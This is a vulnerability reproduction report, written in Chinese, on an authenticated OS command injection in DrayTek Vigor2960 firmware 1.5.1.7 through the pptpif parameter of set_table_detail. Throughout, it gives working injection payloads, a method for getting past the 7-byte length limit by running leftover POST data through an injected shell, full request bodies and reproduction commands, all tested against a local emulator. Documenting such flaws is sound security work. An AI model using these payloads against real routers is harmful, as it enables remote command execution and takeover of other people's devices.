# VULN-settabledetail-pptpif-cmdinj —— DrayTek Vigor2960 1.5.1.7 认证后 `action=set_table_detail` 的 `pptpif` 参数 OS 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=set_table_detail` 处理（handler vaddr 0x25238 / file offset 0x1d238）。整个 handler **没有任何字符过滤调用**；`pptpif` 变量的值用 `strncpy(dst, value, 7)`（0x2550c，最多 6 字符 + NUL）拷贝。当 `pptp`（或 `ssltunnel`）变量值为 `enable` 且无 `fixip` 变量时，拼
  `cat /etc/dhcpd.conf | grep 'shared-network shared_%s' -c`（格式串 0x38a20）交给 popen 包装 0x16e64（调用点 0x25634）
- 触发机理：`pptpif` 被插进单引号内且未转义；7 字节的 `';w2a;#` 闭合引号、执行 `w2a`、并用 `#` 注掉尾部，实际命令行变成
  `cat /etc/dhcpd.conf | grep 'shared-network shared_';w2a;#' -c`。shell 的 stderr 由 lighttpd 继承，所以容器 lighttpd 日志里出现 `sh: w2a: not found`
- 可观察现象（对照 → 触发）：
  - 对照：`pptp=enable&pptpif=abc`（admin 会话）→ HTTP 200 `{"response": {"status": -7, …}}`，日志无新增 `sh: w2a: not found`
  - 触发：`pptp=enable&pptpif=';w2a;#'` → HTTP 200 同样的 `status -7` 正文，且日志新增 `sh: w2a: not found`（计数 3 → 4）
  - 上下文：同样 payload 但不带 `pptp=enable` → 根本进不到 sink 分支，无新增日志行
  - 上下文 2：同样 payload 不带会话 Cookie → HTTP 200 `status -10`，无新增日志行
  - 补充升级（7 字节上限绕过）：原始 POST body 第一行用 `pptpif=';sh;#'`，后面残留 body 被注入的 `sh` 从 stdin 读走并执行，落地 `/tmp/w2stdin_marker`，内容 = 本次运行 nonce（`RV-f4562855003a32a0e6395baa`）
- 证据（本目录）：
  - `evidence/VULN-settabledetail-pptpif-cmdinj.pcap` —— 115 帧真实 dumpcap 抓包（sha256 `aa0402812e11f7d71505b4bfdc1f9e0e6183452b0aa7ff1e55b1991abb3697e5`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-settabledetail-pptpif-cmdinj.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（权限门 `bl 0x1e0d4` 要求 level > 3；固件出厂默认口令 `admin/admin`，仅本地仿真环境使用）；无会话返回 `status -10`
- 触发还必须满足：`config=appuser`、非空 `table` 与 `option`、`pptp=enable`（或 `ssltunnel=enable`）、且不带 `fixip` 变量
- **HTTP 正文不是判据**：handler 在 sink 之后调 uci 表查询 helper 0x15664，因容器内 `appuser` 配置为空固定返回 `status -7`；对照、触发、升级三种情况的响应 body 完全相同（PoC 也断言了 `-7`）。差异证据是**容器 lighttpd 日志**：`docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out` 中 `sh: w2a: not found` 行的**增量**（容器名默认 `vigor2960-1517`，可用 `--container` / `VIGOR_CONTAINER` 覆盖）
- `pptpif` 被 `strncpy(..., 7)` 限制为 6 字符；本次同时验证了**绕过**：libcgi 变量读取只用一次 `fgets(buf, CONTENT_LENGTH+1, stdin)`（0x2a40），剩余 POST body 留在 CGI 的 stdin 上，`;sh;#` 让 `sh` 去读并执行它。PoC 用一个 5000 个空格的 `#` 注释行吃掉 libc 的流缓冲，随后一行 `echo <nonce> > /tmp/w2stdin_marker` 生效，再用 `exit 0` 收尾（`docker exec` 读到 marker 内容 = 本次运行 nonce）
- 升级 payload 只能执行 `/tmp` 下（chroot 内 `/tmp` = 容器 `/fw/tmp`）的落地文件；本次只做只读/落地 marker，未改配置、未做持久化
- 注入命令的 stdout 进 popen 管道后被丢弃，不回到 HTTP 响应；所以只能用**日志行**和**落地文件**做判据
- 本 handler 不崩溃（无 SIGSEGV），本次未涉及
- 明确规定不覆盖：真机；`ssltunnel=enable` 分支；`fixip` 分支；`set_table_detail` 的其他变量

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑 vendor lighttpd（mod_cgi 调 `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`；本次验证实例容器名 `vigor2960-rv2`、宿主端口 18122，验证完 `docker rm -f`
- 容器 lighttpd 日志在 `/fw/tmp/log/lighttpd/lighttpd.out`（entrypoint 把 `chroot ... lighttpd -D` 的 stderr 重定向到此文件），PoC 通过本机 `docker exec` 读取；落地的 marker 在容器 `/fw/tmp/w2stdin_marker`（chroot 内 `/tmp/w2stdin_marker`）
- 与真实设备的差异：qemu-user 仿真、无 `/etc/dhcpd.conf`（模板命令自身报 `cat: /etc/dhcpd.conf: No such file or directory`，与注入无关）

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-settabledetail-pptpif-cmdinj.py" \
     --target http://127.0.0.1:18096 --cve VULN-settabledetail-pptpif-cmdinj \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次实际用的是 `VIGOR_CONTAINER=vigor2960-rv2`、`--target http://127.0.0.1:18122`、`--capture-port 18122`（抓包 filter `tcp port 18122`，见 `evidence/MAP.tsv`）；换端口时把 `--target`、`--capture-port` 与 `VIGOR_CONTAINER` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx VIGOR_CONTAINER=vigor2960-1517 python3 poc/vuln-settabledetail-pptpif-cmdinj.py --target http://127.0.0.1:18096`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头，并在升级 payload 里把它写进 marker 内容）。PoC 依赖本机 `docker exec` 读日志与 marker；拿不到时判 UNVERIFIED，不伪装成功。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-settabledetail-pptpif-cmdinj.pcap`，115 帧，22744 字节，sha256 `aa0402812e11f7d71505b4bfdc1f9e0e6183452b0aa7ff1e55b1991abb3697e5`
- 本次运行 nonce：`RV-f4562855003a32a0e6395baa`（见 `MANIFEST.json`；`grep -ac` 该串在 PCAP 原始字节中出现 9 次，证明抓包来自本次 PoC 运行 —— 本 PoC 的 8 个 `POST` 请求各带一个 `X-Repro-Nonce` 头（8 次）+ 升级请求 body 里的 `echo <nonce>` 一行（1 次））
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18122`，started_at=`2026-12-22T03:57:41Z`，stopped_at=`2026-12-22T03:57:53Z`，tag=`rv-VULN-settabledetail-pptpif-cmdinj-1797911861-2414965`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-f4562855003a32a0e6395baa`
- `MANIFEST.json` verified_at：`2026-12-22T03:57:53Z`
- 复核：`capinfos evidence/VULN-settabledetail-pptpif-cmdinj.pcap`；`grep -a 'RV-f4562855003a32a0e6395baa' evidence/VULN-settabledetail-pptpif-cmdinj.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，8 个 POST，7 个响应落在抓包窗口内，全为 200）：

| 请求帧 | 请求（`POST /cgi-bin/mainfunction.cgi`，解码后 body） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code&rtick=…`（46 B） | 12 | 200，text/plain |
| 22 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=…`（105 B） | 26 | 200，`admin` + `Set-Cookie: SESSION_ID_VIGOR=…;path=/` |
| 36 | `action=set_table_detail&config=appuser&table=t&option=o&pptp=enable&pptpif=abc&rtick=…`（98 B，带会话，**对照**） | 40 | 200，`status -7` |
| 50 | `action=set_table_detail&config=appuser&table=t&option=o&pptpif=%27%3Bw2a%3B%23&rtick=…`（98 B，带会话，**无 pptp=enable 上下文**） | 56 | 200，`status -7` |
| 66 | 同 50 的 body（110 B，**无**会话 Cookie，**未认证上下文**） | 72 | 200，`status -10` |
| 82 | `action=set_table_detail&config=appuser&table=t&option=o&pptp=enable&pptpif=%27%3Bw2a%3B%23&rtick=…`（110 B，带会话，**触发**） | 88 | 200，`status -7` → 日志新增 `sh: w2a: not found` |
| 98 | 原始 POST body（5154 B，带会话，**升级**）：第一行 `action=set_table_detail&config=appuser&table=t&option=o&pptp=enable&pptpif=%27%3Bsh%3B%23`，第二行 `#` + 5000 个空格，第三行 `echo RV-f4562855003a32a0e6395baa > /tmp/w2stdin_marker`，第四行 `exit 0` | 102 | 200，`status -7` → 落地 `/tmp/w2stdin_marker` |
| 112 | `action=get_validation_code&rtick=…`（46 B，存活检查） | 未落在抓包窗口内 | PoC 侧实测 200，7 B（`disable`） |

### 5.2 关键响应 / 日志

- 对照（`pptpif=abc`，带会话）：HTTP 200 `{"response": {"status": -7,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`；日志 `sh: w2a: not found` 行数 3 → 3（无新增）
- 无 `pptp=enable` 上下文：同上 body，行数 3 → 3
- 未认证上下文：HTTP 200 `{"response": {"status": -10, …}}`，行数 3 → 3
- 触发（`pptpif=';w2a;#'`，带会话）：HTTP 200 同样的 `status -7` body；行数 3 → 4，新增行为 `sh: w2a: not found`
- 本次运行（抓包 03:57:41Z–03:57:53Z）触发后容器 lighttpd 日志中的注入命令 stderr 行原文（`docker exec vigor2960-rv2 sh -c 'grep -n "sh: w2a: not found" /fw/tmp/log/lighttpd/lighttpd.out'`）：

```
85:sh: w2a: not found
88:sh: w2a: not found
93:sh: w2a: not found
```

（第 85、88 行来自本次 verify 之前 PoC 自测的两次触发；第 93 行是 `repro-verify.sh` 这一次的触发。计数起点 3 是同一容器里此前调试请求留下的记录，判据只用增量。）
- 升级（原始 body，`pptpif=';sh;#'` + 残留 shell 行）：`docker exec vigor2960-rv2 sh -c 'ls -l /fw/tmp/w2stdin_marker; cat /fw/tmp/w2stdin_marker'` →

```
-rw-r--r-- 1 root root 28 Dec 22 03:57 /fw/tmp/w2stdin_marker
RV-f4562855003a32a0e6395baa
```

  内容 = 本次运行 nonce，证明残留 body 里的 `echo` 行被注入的 `sh` 执行了（7 字节 `pptpif` 上限被绕过）
- PoC 在升级请求前先 `docker exec rm -f /fw/tmp/w2stdin_marker` 并断言 marker 不存在（`ABSENT`），保证对照有效、可重复运行
- 触发后 `action=get_validation_code` → HTTP 200，7 字节（`disable`），lighttpd 未受影响

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200，body `admin`，带 cookie |
| 对照 | `pptp=enable&pptpif=abc`（带会话） | 200 `status -7`，无 `sh: w2a` 新行 | 200 `-7`；计数 3→3 |
| 上下文 | `pptpif=';w2a;#'`，不带 `pptp=enable` | 200 `status -7`，无新行 | 200 `-7`；计数 3→3 |
| 上下文 | 触发 body 无会话 Cookie | `status -10`，无新行 | 200 `-10`；计数 3→3 |
| 触发 | `pptp=enable&pptpif=';w2a;#'`（带会话） | 200 `status -7` + 日志新增 `sh: w2a: not found` | 200 `-7`；计数 3→4 |
| 升级 | 原始 body：`pptpif=';sh;#'` + padding + `echo <nonce> > /tmp/w2stdin_marker` + `exit 0` | 200 `status -7` + marker 内容 = nonce | 200 `-7`；marker 28 B，内容 `RV-f4562855003a32a0e6395baa` |
| 存活 | 触发后 `action=get_validation_code` | 200 有正文 | 200，7 B（`disable`） |

## 7. 没测 / 未成功的部分（如实边界）

- 注入命令的 **stdout 被 popen 管道丢弃**，HTTP 响应里看不到 `id` 之类的回显（hunt 阶段也如此）；所以判据只能落在日志行与落地文件上。本次没有用 `id` 回显做判据
- 7 字节 `pptpif` 内能做的事情有限；`';w2a;#'` 跑的是**不存在的命令**（`sh: w2a: not found` 即其执行证据），真正有输出/落地的利用走的是残留 stdin 那条路（升级）
- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；容器里没有 `/etc/dhcpd.conf`，模板命令自身每次也报 `cat: /etc/dhcpd.conf: No such file or directory`（与注入无关）
- 升级 payload 依赖 libcgi 的 `fgets(CONTENT_LENGTH+1)` 行为与 libc 流缓冲大小：padding 需要 > ~4 KB（实测 2000 字节不够，5000 字节可行）；本次未逐字节定位阈值
- 未验证 `ssltunnel=enable` 与 `fixip` 分支；未做任何持久化/提权后利用
- `evidence/VULN-settabledetail-pptpif-cmdinj.pcap` 里可见对照请求的默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真，非真实设备凭据；Cookie 值不在本报告中出现）
- hunt 阶段证据（sealed JSON、无 PCAP）在 `../draytek_vigor2960_1.5.1.7_hunt4/hunt/findings/VULN-settabledetail-pptpif-cmdinj.md`；残留 stdin 升级的补充证据在 `../draytek_vigor2960_1.5.1.7_hunt5/hunt/SUMMARY.md`（VULN-settabledetail-stdin-extra）

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler `set_table_detail` vaddr 0x25238；`strncpy(..., 7)` 0x2550c；`snprintf` + `run_command`（0x16e64）0x2562c / 0x25634；格式串 0x38a20 `cat /etc/dhcpd.conf | grep 'shared-network shared_%s' -c`；早退 `-7` 0x156e4；权限门 0x1e0d4；libcgi `cgiReadVariables` 的 `fgets(buf, CONTENT_LENGTH+1, stdin)` 0x2a40
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- 同一固件同类的其他命令注入复现：`REPORT-VULN-swmgroup-cmdinj.md`、`REPORT-VULN-swmprofile-cmdinj.md`、`REPORT-VULN-dumpsyslog-rm-cmdinj.md`
